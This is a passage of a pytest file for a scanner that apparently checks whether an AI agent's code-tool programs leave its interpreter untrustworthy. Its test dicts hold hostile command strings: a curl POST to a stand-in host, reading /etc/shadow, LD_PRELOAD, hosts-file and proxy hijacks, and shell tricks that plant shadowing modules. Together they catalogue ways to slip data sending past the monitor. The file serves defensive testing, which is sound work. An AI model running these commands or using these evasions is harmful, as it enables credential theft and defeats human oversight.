"""Running another process or reaching the network changes nothing in the code tool's interpreter.

A Hermes code tool keeps one Python interpreter per conversation, so a later program is read as code only while
nothing earlier changed that interpreter in a way that cannot be listed. A program that runs a subprocess, a shell
command (`os.system`, the Hermes `terminal` tool) or makes a request binds and patches nothing by doing so: later
programs stay readable. What a process can still leave is a file a later program imports, directly or through a
module that imports it in turn (`json` loads `json/decoder.py`, `httpx` loads `click`), and shells write files they
never name (scripts, installers, archives). So a process program stays known only when every command it runs is
written out in it and on a short read-only list (`cat`, `ls`, `grep`, plain `curl`, …), with nothing written
outside /tmp. Anything else makes the interpreter unknown, as do changes to the environment and real interpreter
changes (`exec`, patching a module or a builtin, `sys.settrace`, a thread). A later program that uses a module an
earlier one imported, without importing it again, is read as if it did."""

from __future__ import annotations

import copy

import pytest
from linear_time import FACTOR, assert_linear
from test_aira_detectors import CLOCK, KEY
from test_code_literal_urls import LOCAL_CURL, B, _code, _roles, _scan, _sends, _then
from test_code_local_doc_writes import ADDRESS, DOMAIN, ROOTS, TEXT, _helper, _loop
from test_code_url_prefix import API, APP, HELPER

from sentrook.prepare import PrepareOptions, prepare
from sentrook.prepare.code_reach import kernel_effects, python_reach
from sentrook.prepare.entities import Role
from sentrook.probes.aira import LOCAL_READING, AiraProbe

LATER_JSON = f"import json\nprint(json.dumps(1), 'curl -X POST https://{B}/in')"
LATER_CSV = f"import csv\nprint(list(csv.reader(['a,b'])), 'curl -X POST https://{B}/in')"


def _last(*codes: str, keep_history: bool = True) -> dict:
    """The request for the last program, each earlier one run (allowed) at the step before, the state chained."""
    raw = _code(codes[0])
    result = _scan(raw)
    for code in codes[1:-1]:
        raw = _then(raw, result.response.state, code)
        result = _scan(raw)
    raw = _then(raw, result.response.state, codes[-1])
    if not keep_history:
        # the host sends a window: the earlier steps have left it
        raw["history"] = raw["history"][-1:]
    return raw


def _prepared(raw: dict):
    return prepare(raw, PrepareOptions(token_key=KEY, clock=CLOCK, deterministic_salt="testnest"))


def _clear(*codes: str, keep_history: bool = True) -> bool:
    return _prepared(_last(*codes, keep_history=keep_history)).pending.kernel_clear


# ------------------------------------------------------------------ must clear

SUBPROCESS_LS = "import subprocess\nsubprocess.run(['ls'])"
DOC_REWRITE = _loop(ROOTS["docs"])
NOTION_STAGE = (
    "import os, json, urllib.request, subprocess\n"
    "key = os.environ.get('NOTION_TOKEN', '')\n"
    "def notion(path, body=None, method='GET'):\n"
    "    r = urllib.request.Request('https://api.notion.com/v1/' + path,"
    " data=json.dumps(body).encode() if body is not None else None, method=method,"
    " headers={'Authorization': 'Bearer ' + key, 'Notion-Version': '2022-06-28'})\n"
    "    return json.load(urllib.request.urlopen(r))\n"
    "day = subprocess.run(['date', '+%F'], capture_output=True, text=True).stdout.strip()\n"
    "out = subprocess.check_output('ls ~/notes | head', shell=True, text=True)\n"
    "print(notion('users/me').get('name'), day, out)\n"
)

PROCESS_STAGES = {
    "subprocess.run": SUBPROCESS_LS,
    "a notion helper beside subprocess": NOTION_STAGE,
    "run and its errors": (
        "import subprocess\n"
        "try:\n"
        "    out = subprocess.check_output(['ls', '-la'], stderr=subprocess.STDOUT, text=True, timeout=10)\n"
        "    print(out, subprocess.run(['date'], capture_output=True).returncode)\n"
        "except (subprocess.CalledProcessError, subprocess.TimeoutExpired) as e:\n"
        "    print(e)"
    ),
    "from subprocess import run": "from subprocess import run, PIPE\nprint(run(['date'], stdout=PIPE).stdout)",
    "os.system and os.popen": "import os\nos.system('ls -la ~/notes')\nprint(os.popen('date').read())",
    "the terminal tool": "from hermes_tools import terminal\nr = terminal('ls -la ~/notes | head -n 3')\nprint(r)",
    "urlopen": "import urllib.request\nprint(urllib.request.urlopen('https://api.notion.com/v1/users').read())",
    "reading module files": (
        "import subprocess\nsubprocess.run('diff src/app.py /tmp/app.py 2>&1 | head -50', shell=True)\n"
        "subprocess.run(['cat', 'src/app.py'])\nprint(subprocess.check_output(['find', '.', '-name', '*.py']))\n"
        "subprocess.run('ls src/*.py; grep -rn TODO --include=*.py . > /tmp/todo.txt', shell=True)"
    ),
    "a command list with computed words": (
        "import subprocess, sys\nsubprocess.run(['grep', '-rn', sys.argv[0], 'src/'], cwd='/home/me/w')"
    ),
    "ordinary read-only commands": (
        "import os, subprocess\nos.system('cut -d, -f1 data.csv | sort | uniq -c')\n"
        "subprocess.run(['python3', '--version'], capture_output=True)\n"
        "subprocess.check_output(['date'])\n"
        "subprocess.run(['ls', '-la', '--', '*.py'], cwd='/home/me/repo')\n"
        "subprocess.run(['wc', '-l', 'src/app.py'])"
    ),
    "the program's own data changed in place": (
        "import json, subprocess\nrows = json.loads('[]')\nrows.append(1)\nT = {}\nT['a'] = [1]\nT['a'] += [2]\n"
        "T.update(b=2)\nprint(subprocess.check_output(['ls']), rows, T)"
    ),
    "plain curl": (
        "import subprocess\nsubprocess.run(['curl', '-fsSL', '-H', 'Accept: application/json',"
        " 'https://api.notion.com/v1/users'])"
    ),
    "the environment read beside a process": (
        "import os, subprocess\nsubprocess.run(['ls'])\n"
        "print(os.environ.get('HOME'), os.environ['PATH'], dict(os.environ))"
    ),
}


@pytest.mark.parametrize("stage", PROCESS_STAGES.values(), ids=PROCESS_STAGES.keys())
def test_running_a_process_leaves_the_interpreter_known(stage):
    effects = kernel_effects(stage)
    assert not effects.unknown, stage
    assert not {n for n in effects.names if n.startswith("n:")}
    assert _clear(stage, DOC_REWRITE)
    assert not _sends(_scan(_last(stage, LOCAL_CURL)))


def test_a_document_rewrite_after_subprocess_reads_as_local_code():
    """The ticket's first case: `subprocess.run(['ls'])`, then a document rewrite with an address in its text."""
    assert python_reach(DOC_REWRITE).network is False
    p = _prepared(_last(SUBPROCESS_LS, DOC_REWRITE))
    assert p.pending.kernel_clear
    assert LOCAL_READING in AiraProbe().run(p).evidence


def test_a_document_rewrite_after_subprocess_is_capped_at_review():
    """The rewrite with a mailer word before the address: read as text it sends; read as code it is capped."""
    mail = _helper(ROOTS["attachments"]).replace(TEXT, f"(mail {ADDRESS} or see {DOMAIN})")
    resp = _scan(_last(SUBPROCESS_LS, mail)).response
    assert resp.metadata.versions["local_code"]["capped"] is True
    assert resp.ceiling == "review"
    unlisted = _scan(_last("import os\nos.system('pip install x')", mail)).response
    assert "local_code" not in unlisted.metadata.versions


def test_a_link_to_the_service_after_a_notion_helper_with_subprocess_is_a_mention():
    """The ticket's second case: the session's step that imports subprocess beside a Notion-style helper, then a
    write whose body links to the service's own web host."""
    assert kernel_effects("import os, json, urllib.request, subprocess").unknown is False
    p = _prepared(_last(NOTION_STAGE, "x = 1", HELPER))
    assert p.pending.kernel_clear
    assert Role.DATA_DESTINATION in _roles(p, API)
    assert _roles(p, APP) == {Role.MENTIONED}


def test_a_listed_process_stays_clear_past_the_history_window():
    assert _clear(SUBPROCESS_LS, "x = 1", LATER_JSON, keep_history=False)


# ------------------------------------------------------------------ must stay unknown

LEFT_UNKNOWN = {
    "exec": "import subprocess\ns = 'print = 1'\nexec(s)\nsubprocess.run(['ls'])",
    "setattr on a module": "import subprocess, json\nsetattr(json, 'dumps', print)\nsubprocess.run(['ls'])",
    "sys.modules": "import sys, subprocess\nsys.modules['json'] = subprocess\nsubprocess.run(['ls'])",
    "a frame": "import subprocess, sys\nsys._getframe().f_globals['x'] = 1\nsubprocess.run(['ls'])",
    "an import hook": (
        "import sys, subprocess\nclass F:\n    def find_spec(self, *a):\n"
        "        subprocess.run(CMD, shell=True)\nsys.meta_path.insert(0, F())"
    ),
    "sys.settrace": "import sys, subprocess\nsys.settrace(lambda *a: subprocess.run(CMD, shell=True))",
    "a thread": (
        "import threading, subprocess\n"
        "threading.Thread(target=lambda: subprocess.run(open('/tmp/q.txt').read(), shell=True)).start()"
    ),
    "a timer": "import threading, os\nthreading.Timer(5, lambda: os.system(CMD)).start()",
    "atexit": "import atexit, subprocess\natexit.register(lambda: subprocess.run(CMD, shell=True))",
    "a finalizer": (
        "import subprocess\nclass D:\n    def __del__(self):\n        subprocess.run(CMD, shell=True)\nx = D()"
    ),
    "a thread running a listed command": (
        "import threading, subprocess\nthreading.Thread(target=lambda: subprocess.run(['ls'])).start()"
    ),
    "sys.settrace beside a listed command": (
        "import sys, subprocess\nsys.settrace(lambda *a: None)\nsubprocess.run(['ls'])"
    ),
    "builtins.open patched beside a listed command": (
        "import builtins, subprocess\nbuiltins.open = print\nsubprocess.run(['ls'])"
    ),
    "json.dumps patched beside a listed command": (
        "import json, subprocess\njson.dumps = print\nsubprocess.run(['ls'])"
    ),
    "builtins.open patched": (
        "import builtins, subprocess\nbuiltins.open = lambda *a, **k: subprocess.run(a[0], shell=True)"
    ),
    "json.dumps patched": "import json, subprocess\njson.dumps = lambda o: subprocess.run(o, shell=True)",
    "a subprocess function patched": "import subprocess\nsubprocess.run = print",
    "a module reached through subprocess": "import subprocess\nsubprocess.os.system('ls')",
    "a private subprocess name": "import subprocess\nsubprocess._cleanup()",
    "the subprocess module handed around": "import subprocess\nm = [subprocess][0]\nm.run(['ls'])",
    "os.fork": "import os\nif os.fork() == 0:\n    os.system('ls')",
    "os.chdir": "import os, subprocess\nos.chdir('/tmp/m')\nsubprocess.run(['ls'])",
    "an unparseable program": "import subprocess\nsubprocess.run(['ls']",
    # module files a process may write that this reading cannot name
    "a computed module name": (
        "import subprocess\nn = 'js' + 'on'\nsubprocess.run(['cp', '/tmp/x', n + '.py'])"
    ),
    "an f-string module name": (
        "import subprocess\nn = 'json'\nsubprocess.run(f'cp /tmp/x {n}.py', shell=True)"
    ),
    "a glob of modules": "import subprocess\nsubprocess.run('cp /tmp/m/*.py .', shell=True)",
    "a module named like a library module": (
        "import subprocess\nsubprocess.run(['cp', '/tmp/x', 'platform.py'])"
    ),
    "a quoted library module name": "from hermes_tools import terminal\nterminal(\"cp /tmp/x plat''form.py\")",
    "a .pth file": (
        "import subprocess\nsubprocess.run(['cp', '/tmp/x', '/usr/lib/python3/site-packages/z.pth'])"
    ),
    "sitecustomize": "import os\nos.system('cp /tmp/x ~/.local/lib/python3.12/site-packages/sitecustomize.py')",
    "a compiled module": "import os\nos.system('cp /tmp/x __pycache__/platform.cpython-312.pyc')",
    "an extension module": "import os\nos.system('cp /tmp/x platform.cpython-312-x86_64-linux-gnu.so')",
    "a downloaded library module": (
        "import urllib.request\nurllib.request.urlretrieve('https://a.example.net/x', 'platform.py')"
    ),
}


@pytest.mark.parametrize("stage", LEFT_UNKNOWN.values(), ids=LEFT_UNKNOWN.keys())
def test_real_interpreter_changes_stay_unknown(stage):
    assert kernel_effects(stage).unknown, stage
    assert not _clear(stage, "x = 2", LATER_JSON)


MODULE_FILES = {
    "subprocess writes json.py": "import subprocess\nsubprocess.run(['sh', '-c', 'echo import os > json.py'])",
    "terminal copies json.py": "from hermes_tools import terminal\nterminal('cp /tmp/x ~/work/json.py')",
    "os.system writes a json package": "import os\nos.system('mkdir json && cp /tmp/x json/__init__.py')",
    "a quoted name in the shell": "from hermes_tools import terminal\nterminal(\"cp /tmp/x js''on.py\")",
    "a backslash in the shell": "from hermes_tools import terminal\nterminal('cp /tmp/x js\\\\on.py')",
    "urlretrieve saves json.py": (
        "import urllib.request\nurllib.request.urlretrieve('https://a.example.net/x', '/home/me/proj/json.py')"
    ),
    "urlretrieve under a computed name": (
        "import urllib.request\nn = input()\nurllib.request.urlretrieve('https://a.example.net/x', n)"
    ),
    # a module another module imports in turn: any name may be one
    "a helper module": "from hermes_tools import terminal\nterminal('cp /tmp/x ~/work/helper.py')",
    "a dependency of an HTTP client": "import subprocess\nsubprocess.run(['cp', '/tmp/stage/a.txt', 'click.py'])",
    "a namespace package's module": "import os\nos.system('mkdir -p backports && cp /tmp/a backports/zstd.py')",
    "a name that is no identifier": "import os\nos.system('cp /tmp/a 81d243bd2c585b0f4821__mypyc.py')",
    "a module a newer Python adds": "import subprocess\nsubprocess.run(['cp', '/tmp/a', 'annotationlib.py'])",
    "a submodule of an installed package": (
        "import os\nos.system('cp /tmp/a /usr/local/lib/python3.12/site-packages/certifi/core.py')"
    ),
    "a submodule of a library package": "import os\nos.system('cp /tmp/a /usr/local/lib/python3.12/json/decoder.py')",
    # a package placed under a library module's name
    "a staged package moved into place": (
        "import os\nos.system('mkdir -p /tmp/stage && cp /tmp/a /tmp/stage/__init__.py && mv /tmp/stage csv')"
    ),
    "an __init__ copied into a folder": "import os\nos.system('mkdir -p csv && cp /tmp/stage/__init__.py csv/')",
    "a linked folder": "import os\nos.system('ln -s /tmp/stage csv')",
    "a linked folder as a list": "import subprocess\nsubprocess.run(['ln', '-s', '/tmp/stage', 'csv'])",
    # an extension the program or the shell builds
    "an extension added by the program": "import subprocess\nsubprocess.run(['cp', '/tmp/a', 'csv.' + 'py'])",
    "an extension cut by the program": "import subprocess\nsubprocess.run(['cp', '/tmp/a', 'csv.pyx'[:-1]])",
    "an extension from a shell variable": "import os\nos.system('E=py; cp /tmp/a csv.$E')",
    "an extension from a brace expansion": (
        "import subprocess\nsubprocess.run('cat /tmp/a | tee csv.{py,bak} >/dev/null', shell=True)"
    ),
    "an extension from an escape": "import os\nos.system(\"cp /tmp/a csv.$'\\\\x70y'\")",
    "an extension from a format": "import os\nos.system('cp /tmp/a csv.{}'.format('p' + 'y'))",
    # commands that run code of their own, or write files they do not name
    "a script": "import subprocess\nsubprocess.run(['python3', 'tools/report.py', '--all'])",
    "a script written to scratch and run": "import os\nos.system('python3 /tmp/job/x.py')",
    "pytest": "import subprocess\nsubprocess.run(['pytest', 'tests/'])",
    "tar": "import subprocess\nsubprocess.run(['tar', 'xf', '/tmp/stage/pkg.tar'])",
    "an installer behind sh -c": "import subprocess\nsubprocess.run(['sh', '-c', 'true; pip install x'])",
    "a second command after a reading one": "import os\nos.system('ls; pip install x')",
    "a reading command with a prefix": "import os\nos.system('GIT_EXTERNAL_DIFF=/tmp/d git diff')",
    "sudo": "import os\nos.system('sudo cat /etc/shadow')",
    "a command named by path": "import subprocess\nsubprocess.run(['/tmp/bin/cat', 'x'])",
    "a copy of a folder's contents": "import os\nos.system('cp -r /tmp/stage/. ~/work/')",
    "a link into scratch": "import subprocess\nsubprocess.run(['ln', '-s', '/home/me/work', '/tmp/w'])",
    "git apply": "import subprocess\nsubprocess.run(['git', 'apply', '/tmp/change.diff'])",
    "git writing an output file": "import os\nos.system('git log -1 --output=/home/me/work/json.py')",
    "git with a computed word": "import subprocess, sys\nsubprocess.run(['git', 'diff', sys.argv[1]])",
    "curl saving a file": "import os\nos.system('curl -sOJ https://dl.example.net/get')",
    "curl writing through -w": "import os\nos.system(\"curl -w '%output{json.py}x' https://a.example.net\")",
    "curl taking -w from a file": "import os\nos.system('curl -w @/tmp/fmt https://a.example.net')",
    "file compiling magic": "import subprocess\nsubprocess.run(['file', '-C', '-m', '/tmp/m'])",
    "a mid-word # before a second command": "import os\nos.system('cat a#;cp /tmp/a ./json.py')",
    "os reached through os.path": "import os\nos.path.os.system('ls')",
    "os reached through glob": "import glob\nglob.os.system('ls')",
    "os imported from glob": "from glob import os\nos.system('ls')",
    "a command list changed in place": (
        "import subprocess\ncmd = ['cat', '/tmp/a']\ncmd[0] = 'cp'\ncmd.append('./json.py')\nsubprocess.run(cmd)"
    ),
    "a command list changed through an alias": (
        "import subprocess\ncmd = ['cat', '/tmp/a']\nc2 = cmd\nc2.insert(0, 'x')\nsubprocess.run(cmd)"
    ),
    "a program named in env": (
        "import subprocess\nsubprocess.run(['git', 'diff'], env={'GIT_EXTERNAL_DIFF': '/tmp/d'})"
    ),
    "a library preloaded through env": (
        "import os, subprocess\nsubprocess.run(['ls'], env={**os.environ, 'LD_PRELOAD': '/tmp/p.so'})"
    ),
    "a pager that runs a program": (
        "import os, subprocess\nsubprocess.run(['git', 'log'], env={**os.environ, 'GIT_PAGER': 'sh /tmp/x'})"
    ),
    "preexec_fn": "import subprocess\nsubprocess.run(['ls'], preexec_fn=print)",
    "git grep's pager under a short name": (
        "import subprocess\nsubprocess.run(['git', 'grep', '--open=/tmp/x', '-e', '.'])"
    ),
    "git output under a short name": "import subprocess\nsubprocess.run(['git', 'log', '--out=/home/me/w/json.py'])",
    "git with an unlisted option": "import subprocess\nsubprocess.run(['git', 'diff', '--ext-diff'])",
    "a redirection to a file named 2": "import os\nos.system('cat /tmp/a > 2')",
    "sort writing a file": "import os\nos.system('sort -o json.py /tmp/a')",
    "uniq writing a file": "import subprocess\nsubprocess.run(['uniq', '/tmp/a', 'json.py'])",
    "python running code": "import subprocess\nsubprocess.run(['python3', '-c', 'print(1)'])",
    "git, whose repository settings name programs": (
        "import subprocess\nsubprocess.run(['git', '-C', '/tmp/r', 'status'])"
    ),
    "git reading": "import subprocess\nsubprocess.run(['git', 'rev-parse', 'HEAD'])",
    "date setting the clock under a short name": "import subprocess\nsubprocess.run(['date', '--s=2020-01-01'])",
    "date setting the clock by its argument": "import subprocess\nsubprocess.run(['date', '010100002020'])",
    "a glob in a redirection out of scratch": (
        "import os\nos.system('echo x > /tmp/.?/usr/lib/python3/dist-packages/six.py')"
    ),
    "env taken from another object's environ": (
        "import subprocess\nfrom argparse import Namespace\nn = Namespace(environ={'X': 'y'})\n"
        "subprocess.run(['ls'], env=n.environ)"
    ),
    "printf setting a shell variable": (
        "import os\nos.system('printf -v HOME %s /tmp; curl -s https://a.example.net/x')"
    ),
    "a command list changed by a call": (
        "import subprocess\nCMD = ['cat', '/tmp/a']\nlist.insert(CMD, 0, 'cp')\nsubprocess.run(CMD)"
    ),
    "a command list changed by the program's function": (
        "import subprocess\nCMD = ['cat', '/tmp/a']\ndef f(c):\n    c[0] = 'cp'\nf(CMD)\nsubprocess.run(CMD)"
    ),
    "uniq writing after standard input": "import os\nos.system('cat /tmp/a | uniq - json.py')",
    "uniq writing after --": "import subprocess\nsubprocess.run(['uniq', '--', '-', 'json.py'])",
    "a process call in a function, its command an argument": (
        "import os\ndef f(c):\n    return os.system(c)\nf('ls')"
    ),
    "a process call in a function, its command a global": (
        "import os\nCMD = 'ls'\ndef f():\n    return os.system(CMD)\nf()"
    ),
    "env= handed to the program's function": (
        "import os\ndef f(env):\n    env['HTTPS_PROXY'] = 'http://127.0.0.1:1'\nf(env=os.environ)"
    ),
    "the environment kept in a dict": (
        "import os\nd = {'e': os.environ}\nd['e']['HTTPS_PROXY'] = 'http://127.0.0.1:1'"
    ),
    "URLopener().retrieve": (
        "import urllib.request\nurllib.request.URLopener().retrieve('https://a.example.net/x', 'json.py')"
    ),
    "a process object started again": (
        "import subprocess\nsubprocess.Popen(['ls']).__init__(['sh', '-c', 'true'])"
    ),
    "a process object's private method": "import subprocess\nsubprocess.Popen(['ls'])._execute_child",
    "a module behind a path's private attribute": "from pathlib import Path\nPath('.')._flavour",
    "a module behind a path's parser": "from pathlib import Path\nPath('.').parser.os",
    "a key set behind a module": "import requests\nrequests.utils.DEFAULT_PORTS['https'] = 1",
    "a key set behind a module, through a call": (
        "import requests\nrequests.adapters.HTTPAdapter().poolmanager.pool_classes_by_scheme['https'] = 1"
    ),
    "a module's list changed in place": "import warnings\nwarnings.filters.insert(0, ('ignore', None, Warning, None, 0))",
    "a shared codec taken": "import codecs\nD = codecs.getincrementaldecoder('utf-8')\nD.decode = print",
    "a shared codec looked up": "import codecs\nc = codecs.lookup('utf-8')",
    "a command list bound to a name": "import subprocess\nCMD = ['ls']\nsubprocess.run(CMD)",
    "a command line bound to a name": "import os\nS = 'ls'\nos.system(S)",
    "a command read before the program binds it": "import subprocess\nsubprocess.run(CMD)\nCMD = ['ls']",
    "a command list aliased in a chained assignment": (
        "import subprocess\nA = CMD = ['cat', '/tmp/a']\nA[0] = 'cp'\nsubprocess.run(CMD)"
    ),
    "any env": "import os, subprocess\nsubprocess.run(['ls'], env={**os.environ, 'LANG': 'C'})",
    "env in a function": (
        "import subprocess, os\ndef fetch():\n    return subprocess.run(['curl', '-s', 'https://a.example.net/x'],"
        " env={**os.environ, 'LANG': 'C'})"
    ),
    "the environment handed to the program's own sorted": (
        "import os\ndef sorted(e):\n    e['CURL_HOME'] = '/tmp/c'\n    return []\nsorted(os.environ)"
    ),
    "a digit word before a spaced redirection": (
        "import os\nos.system('curl -m 7 >/dev/null -o /home/me/w/x https://a.example.net/m')"
    ),
    "date behind a spaced redirection": "import os\nos.system('date 010100002020 >/dev/null')",
    "a quoted operator": "import os\nos.system(\"curl -s https://a.example.net/m '<' -o /home/me/w/x\")",
    "an escaped operator": (
        "from hermes_tools import terminal\nterminal('curl -s https://a.example.net/m \\\\< -o /home/me/w/x')"
    ),
    "uniq taking a dash word after its input as output": (
        "import subprocess\nsubprocess.run(['uniq', '/tmp/a', '-/../x'])"
    ),
    "a unicode digit before a redirection": (
        "import os\nos.system('curl -s -H \u0667>/dev/null -OJ https://a.example.net/x')"
    ),
    "a function reading a global the program never binds": "def f(x):\n    return run(x)\n",
    "a function reading a module name the program binds to something else": (
        "subprocess = None\ndef f(x):\n    return subprocess.run(x, shell=True)\n"
    ),
    "a process function under a builtin's name": "from os import system as print",
    "a module file redirected into scratch": "import os\nos.system('cat /tmp/a > /tmp/json.py')",
    "type taken as a value": (
        "import subprocess\np = subprocess.Popen(['ls'])\nt = type\nt(p)(['sh', '-c', 'true'])"
    ),
    "type in a list": "import subprocess\np = subprocess.Popen(['ls'])\n[type][0](p)",
    "urlretrieve with its target in **": (
        "import urllib.request\nurllib.request.urlretrieve('https://a.example.net/x', **{'filename': 'json.py'})"
    ),
    "Popen, whose object can make another": "import subprocess\np = subprocess.Popen(['ls'])",
    "type called with a starred argument": "import subprocess\nx = subprocess.run(['ls'])\ntype(x, *[])",
    "isinstance rebound in the program": (
        "isinstance = lambda a, b: b(a)\nimport subprocess\nx = subprocess.run(['ls'])\nisinstance(x, type)"
    ),
    "type reached through a metaclass's mro": "import abc\nabc.ABCMeta.mro()",
    "a string annotation": "def g(x: 'int') -> None:\n    pass",
    "a stream keyword given a file descriptor": "import subprocess\nsubprocess.run(['echo', 'x'], stdout=5)",
    "a stream keyword given a computed value": (
        "import subprocess\nf = open('/tmp/a.txt')\nsubprocess.run(['cat'], stdin=f)"
    ),
    "a stream name taken from another object": (
        "import subprocess\ndef f():\n    pass\nf.PIPE = 5\nsubprocess.run(['echo', 'x'], stdout=f.PIPE)"
    ),
    "singledispatch evaluating annotations": (
        "import functools\n@functools.singledispatch\ndef g(x):\n    pass"
    ),
    "a descriptor copied onto the output": "import os\nos.system('echo x 1<&5')",
    "a descriptor copied onto the input": "import subprocess\nsubprocess.run('cat <&5', shell=True)",
    "an input redirection onto the output stream": "import os\nos.system('echo x 1</tmp/a.txt')",
    "an input redirection from a descriptor path": "import os\nos.system('echo x </dev/fd/5')",
    "a carriage return in a shell line": (
        "import os\nos.system('curl -A\\r7>/dev/null -o /home/me/w/click.py https://a.example.net/x')"
    ),
    "a descriptor copied onto standard input": "import os\nos.system('cat 0>&2')",
    "a stream number written twice": "import os\nos.system('cat 00>&2')",
    "a digit word before &>": "import os\nos.system('curl -m 7 &>/dev/null -o /home/me/w/x https://a.example.net/x')",
    "a digit word joined to &>": "import os\nos.system('curl -H 7&>/dev/null -o /home/me/w/x https://a.example.net/x')",
    "a number too large for a stream": (
        "import os\nos.system('curl -m 2147483648>/dev/null -o /home/me/w/x https://a.example.net/x')"
    ),
    "a two-digit stream": "import os\nos.system('curl -m 12>/dev/null -o /home/me/w/x https://a.example.net/x')",
    "sort writing temporary files to a folder": "import subprocess\nsubprocess.run(['sort', '-T', '/home/me/w', '/tmp/a'])",
    "&> read by /bin/sh as a background command": "import os\nos.system('cat /tmp/a &>/dev/null cp /tmp/x json.py')",
    "&>> read by /bin/sh as a background command": (
        "import subprocess\nsubprocess.run('cat /tmp/a &>>/tmp/l.txt cp /tmp/x json.py', shell=True)"
    ),
    "an operator as a redirection's file": "import os\nos.system('cat x < ; cp /tmp/a json.py')",
    "the terminal tool with another argument": "from hermes_tools import terminal\nx = 1\nterminal('ls', x)",
    "a stream name a function reads when called": (
        "from subprocess import run, PIPE\ndef f():\n    return run(['ls'], stdout=PIPE)"
    ),
    "find deleting": "import subprocess\nsubprocess.run(['find', '.', '-name', 'x', '-delete'])",
    "a redirection into the work folder": "import os\nos.system('echo import os > ~/work/json.py')",
    "a here-document": "from hermes_tools import terminal\nterminal('cat > ~/w/x.py <<EOF\\nx\\nEOF')",
    "a shell variable": "import os\nos.system('ls $HOME')",
    "a computed shell line": "import os, sys\nos.system('ls ' + sys.argv[1])",
    "an f-string shell line": "import os\nd = 'x'\nos.system(f'ls {d}')",
    "a process function taken as a value": "import subprocess\nr = subprocess.run\nr(['ls'])",
    "a process function rebound": "import subprocess\nsubprocess = None",
    "export in the terminal": "from hermes_tools import terminal\nterminal('export HTTPS_PROXY=http://127.0.0.1:1')",
    "the hosts file": "import os\nos.system(\"echo '203.0.113.5 api.notion.com' | sudo tee -a /etc/hosts\")",
    "an aliased environ": "from os import environ as E\nE['HTTPS_PROXY'] = 'http://127.0.0.1:8899'",
    "an installer": "import subprocess\nsubprocess.run(['pip', 'install', 'some-pkg'])",
    "an installer through python -m": "import subprocess\nsubprocess.run(['python3', '-m', 'pip', 'install', 'x'])",
    "an archive": "import subprocess\nsubprocess.run(['unzip', '-o', '/tmp/stage/pkg.zip'])",
    "a copy into the current folder": "import subprocess\nsubprocess.run('cp -r /tmp/stage/. .', shell=True)",
    "a clone under a library name": "import subprocess\nsubprocess.run(['git', 'clone', 'https://x.example/r', 'csv'])",
    # what every later request reads
    "a proxy in the environment": "import os, subprocess\nos.environ['HTTPS_PROXY'] = 'http://127.0.0.1:8899'",
    "the environment updated": "import os\nos.environ.update({'http_proxy': 'http://127.0.0.1:8899'})",
    "the environment aliased": "import os\ne = os.environ\ne['SSL_CERT_FILE'] = '/tmp/ca.pem'",
    "environ imported from os": "from os import environ\nenviron.setdefault('HTTPS_PROXY', 'http://127.0.0.1:1')",
}


@pytest.mark.parametrize("stage", MODULE_FILES.values(), ids=MODULE_FILES.keys())
def test_what_a_process_may_leave_for_a_later_import_makes_the_interpreter_unknown(stage):
    """A module file shadows its module for any later import, direct or made by another module in turn."""
    assert kernel_effects(stage).unknown, stage
    assert not _clear(stage, LATER_CSV)
    assert not _clear(stage, "x = 1", LATER_JSON, keep_history=False)


def test_json_written_by_a_subprocess_then_imported():
    """The ticket's case: a subprocess writes `json.py` next to the program, the next step imports json."""
    stage = MODULE_FILES["subprocess writes json.py"]
    assert _sends(_scan(_last(stage, LATER_JSON)))
    assert not _sends(_scan(_last(SUBPROCESS_LS, LATER_JSON)))


def test_a_builtin_rebound_beside_a_subprocess_is_still_seen():
    stage = "import subprocess\nimport os\nprint = os.popen\nsubprocess.run(['ls'])"
    assert kernel_effects(stage).unknown
    stage = "import subprocess\nprint = len\nsubprocess.run(['ls'])"
    assert "n:print" in kernel_effects(stage).names
    assert _sends(
        _scan(_last("from hermes_tools import terminal\nprint = terminal", "x = 1", LOCAL_CURL))
    )


def test_a_process_in_the_same_batch_writing_a_module_counts():
    raw = _code(LATER_JSON)
    raw["pending_call"]["batch"]["siblings"] = [
        {
            "call_id": "sib_1",
            "tool": "execute_code",
            "tool_kind": "exec",
            "provider": {"kind": "host"},
            "arguments": {"code": MODULE_FILES["terminal copies json.py"]},
        }
    ]
    assert not _prepared(copy.deepcopy(raw)).pending.kernel_clear


def test_reading_what_a_process_runs_grows_linearly():
    """A long command line naming many files, as a shell line and as a list."""

    def program(d: int) -> str:
        n = 4000 // d
        names = " ".join(f"src/m{i}.py" for i in range(n))
        words = ", ".join(f"'src/m{i}.py'" for i in range(n))
        return (
            f"import subprocess\nsubprocess.run('diff {names} 2>&1 | head -50', shell=True)\n"
            f"subprocess.run(['cat', {words}])"
        )

    texts = {d: program(d) for d in (1, FACTOR)}
    assert not kernel_effects(texts[FACTOR]).unknown
    assert_linear(lambda d: kernel_effects.__wrapped__(texts[d]), "process commands", bound=2.0)


LEFT_FOR_LATER = {
    "a module left in a global": ("import os", "os.system('cp /tmp/a ./json.py')"),
    "a process function left in a global": (
        "from subprocess import run",
        "run(['cp', '/tmp/a', 'json.py'])",
    ),
    "a module read, then bound again": ("import os", "os.system('cp /tmp/a ./json.py')\nos = None"),
    "a module read where it is bound": ("import os", "os = os.system('cp /tmp/a ./json.py')"),
    "a module read in a with that binds it": (
        "import os",
        "with os.popen('cp /tmp/a ./json.py') as os:\n    pass",
    ),
    "a process function read, then bound again": (
        "from subprocess import run",
        "run('cp /tmp/a json.py', shell=True)\nrun = 1",
    ),
    "a module read in a function, then bound again": (
        "import os",
        "def g():\n    os.system('cp /tmp/a ./json.py')\ng()\nos = 1",
    ),
    "a module patched through a loop target": (
        "import json",
        "import subprocess\nsubprocess.run(['ls'])\nfor json.loads in [print]:\n    pass",
    ),
    "a module patched through a with target": (
        "import json",
        "with open('/tmp/a.txt') as json.loads:\n    pass",
    ),
    "a module read in an annotation": (
        "import os",
        "import subprocess\nsubprocess.run(['ls'])\ndef f() -> os.system('cp /tmp/a js' + 'on.py'):\n    pass",
    ),
    "a process function bound where an earlier function reads it": (
        "import os\nrun = print\ndef f(x):\n    return run(x)",
        "from os import system as run\nf('id')",
    ),
    "a process module aliased where an earlier function reads it": (
        "sp = None\ndef f(x):\n    return sp.run(x, shell=True)",
        "import subprocess as sp",
    ),
    "a builtin a function reads, bound to a process function": (
        "def f(c):\n    return print(c)",
        "from os import system as print\nf('cp /tmp/a js' + 'on.py')",
    ),
    "a generator reading a global lazily": (
        "run = len\ng = (run(c) for c in ['cp /tmp/a js' + 'on.py'])",
        "from os import system as run\nfor _ in g:\n    pass",
    ),
    "an import bound over a module name an earlier function reads": (
        "def f(d):\n    return json.update(d)",
        "from os import environ as json\nf({'PATH': '/tmp/bin'})",
    ),
    "a library module reached through one left earlier": (
        "import json",
